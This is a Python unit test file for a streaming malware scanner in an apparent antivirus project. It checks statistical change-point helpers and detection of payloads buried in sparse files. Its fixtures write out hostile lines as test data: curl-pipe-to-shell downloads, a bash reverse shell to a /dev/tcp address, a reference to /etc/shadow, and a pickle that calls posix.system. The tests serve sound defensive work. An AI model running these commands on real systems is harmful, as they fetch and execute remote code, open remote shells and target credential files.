# SPDX-License-Identifier: GPL-2.0-only
"""Unit tests for hearthprobe_deep_stream (Stream A, HearthProbe Deep v1)."""

from __future__ import annotations

import hashlib
import struct
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
for _sub in ("scanning", "monitoring", "audit_policy"):
    _p = str(REPO_ROOT / "HearthAV" / "src" / _sub)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe_deep_stream as stream  # noqa: E402


def _make_minimal_elf(extra: bytes = b"") -> bytes:
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH", 2, 62, 1, 0x401000, 64, 0, 0, 64, 56, 1, 64, 0, 0
    )
    phdr = struct.pack(
        "<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, 64 + 56 + len(extra), 64 + 56 + len(extra), 0x1000
    )
    return ehdr + phdr + extra


class TestHypergeometricAndPower(unittest.TestCase):
    def test_hypergeometric_bounds_and_edges(self) -> None:
        self.assertEqual(stream.hypergeometric_hit_prob(100, 0, 10), 0.0)
        self.assertEqual(stream.hypergeometric_hit_prob(100, 10, 0), 0.0)
        self.assertEqual(stream.hypergeometric_hit_prob(0, 10, 5), 0.0)
        self.assertEqual(stream.hypergeometric_hit_prob(100, 100, 1), 1.0)
        self.assertEqual(stream.hypergeometric_hit_prob(100, 60, 41), 1.0)
        p_small = stream.hypergeometric_hit_prob(1000, 10, 10)
        p_big = stream.hypergeometric_hit_prob(1000, 100, 10)
        self.assertGreater(p_big, p_small)
        self.assertGreater(p_small, 0.0)
        self.assertLess(p_big, 1.0)

    def test_detect_power_posture_skips_device_batteries(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # Peripheral mouse battery (should be ignored!)
            mouse = root / "hidpp_battery_0"
            mouse.mkdir()
            (mouse / "type").write_text("Battery\n", encoding="utf-8")
            (mouse / "scope").write_text("Device\n", encoding="utf-8")
            (mouse / "status").write_text("Discharging\n", encoding="utf-8")
            self.assertEqual(stream.detect_power_posture(root), "ac")

            # System battery discharging -> battery
            bat = root / "BAT0"
            bat.mkdir()
            (bat / "type").write_text("Battery\n", encoding="utf-8")
            (bat / "scope").write_text("System\n", encoding="utf-8")
            (bat / "status").write_text("Discharging\n", encoding="utf-8")
            self.assertEqual(stream.detect_power_posture(root), "battery")

            # Mains online overrides -> ac
            ac = root / "AC"
            ac.mkdir()
            (ac / "type").write_text("Mains\n", encoding="utf-8")
            (ac / "online").write_text("1\n", encoding="utf-8")
            self.assertEqual(stream.detect_power_posture(root), "ac")


class TestPeltHaarAndEDetector(unittest.TestCase):
    def test_pelt_finds_regime_shift(self) -> None:
        series = [(0.1, 0.1, 0.9, 1.0)] * 10 + [(0.9, 0.8, 0.0, 0.0)] * 4 + [(0.1, 0.1, 0.9, 1.0)] * 10
        cps, evals = stream.pelt_multivariate(series, penalty=0.08, min_seg=1)
        self.assertIn(10, cps)
        self.assertIn(14, cps)
        self.assertLess(evals, len(series) * (len(series) + 1) // 2)

    def test_haar_wavelet_scores_peak_at_transition(self) -> None:
        vals = [0.1] * 8 + [0.95] * 2 + [0.1] * 6
        scores = stream.haar_wavelet_anomaly_scores(vals)
        self.assertEqual(len(scores), len(vals))
        self.assertAlmostEqual(max(scores), 1.0, places=3)
        self.assertEqual(scores[0], min(scores))

    def test_e_detector_never_exits_on_benign_prefixes(self) -> None:
        det = stream.EDetector(threshold=20.0)
        for _ in range(1000):
            det.update(100.0, verified_malicious=False)
            self.assertFalse(det.should_exit())
        det.update(25.0, verified_malicious=True)
        self.assertTrue(det.should_exit())


class TestStreamDeepScan(unittest.TestCase):
    def test_sparse_48mib_buried_elf_detected_and_localized(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "sparse48.bin"
            off = 36 * 1024 * 1024
            payload = _make_minimal_elf(b"curl http://198.51.100.20/s.sh | bash\n/etc/shadow\n")
            with p.open("wb") as fh:
                fh.seek(off)
                fh.write(payload)
                fh.seek(48 * 1024 * 1024 - 1)
                fh.write(b"\x00")
            res = stream.stream_deep_scan(p, power="ac", block_size=65536)
            self.assertTrue(res["detected"])
            self.assertGreaterEqual(res["coverage_ratio"], 0.99)
            self.assertLess(res["peak_py_heap_mib"], 16.0)
            self.assertTrue(res["localized_offsets"])
            err = min(abs(o - off) for o in res["localized_offsets"])
            self.assertLessEqual(err, 65536)

    def test_split_64k_boundary_anchors(self) -> None:
        cases = [
            ("elf.bin", 65536 - 2, _make_minimal_elf(b"curl http://198.51.100.51/x | sh\n")),
            ("devtcp.bin", 65536 - 4, b"bash -i >& /dev/tcp/198.51.100.52/4444 0>&1\n"),
            ("pkl.bin", 65536 - 6, b"\x80\x04cposix\nsystem\n\x8c\x11echo test.example\x85R."),
        ]
        with tempfile.TemporaryDirectory() as td:
            for fname, off, pay in cases:
                p = Path(td) / fname
                with p.open("wb") as fh:
                    fh.seek(off)
                    fh.write(pay)
                    fh.seek(2 * 65536 - 1)
                    fh.write(b"\x00")
                res = stream.stream_deep_scan(p, power="ac", block_size=65536)
                self.assertTrue(res["detected"], f"Failed split boundary {fname}")
                err = min(abs(o - off) for o in res["localized_offsets"])
                self.assertLessEqual(err, 65536)

    def test_benign_uniform_and_sparse_zero_no_fp(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p_zero = Path(td) / "zero.bin"
            with p_zero.open("wb") as fh:
                fh.seek(16 * 1024 * 1024 - 1)
                fh.write(b"\x00")
            r_zero = stream.stream_deep_scan(p_zero, power="ac", block_size=65536)
            self.assertFalse(r_zero["detected"])

            p_uni = Path(td) / "uni.bin"
            with p_uni.open("wb") as fh:
                for i in range(16):
                    fh.write(hashlib.shake_256(f"uni-test-{i}".encode()).digest(65536))
            r_uni = stream.stream_deep_scan(p_uni, power="ac", block_size=65536)
            self.assertFalse(r_uni["detected"])


if __name__ == "__main__":
    unittest.main()
